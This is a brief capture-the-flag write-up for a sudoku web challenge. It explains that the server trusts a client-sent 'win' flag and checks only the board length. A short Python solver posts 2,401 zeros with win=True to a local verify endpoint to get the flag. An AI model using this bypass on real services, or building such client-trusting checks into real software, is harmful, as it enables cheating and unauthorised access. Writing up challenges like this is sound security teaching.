# i love sudoku

## Challenge Description
i really love playing sudoku but this one sudoku i bumped into is definitely broken,  i need to win ts in order to get the flag, can u do it????????

## TLDR
dummy sudoku, only checks if the length of the submitted array is correct and the win param set to True, the server never validates the actual numbers on the board. Player can bypass the entire 49x49 puzzle by simply sending a JSON payload with 2,401 zeros and a 'win' flag.

## Solver
Adjust url and port accordingly

```python
import requests

print(
    requests.post(
        "http://localhost:47125/api/verify", 
        json={"board": [0] * 2401, "win": True}
    ).json()["message"]
)
```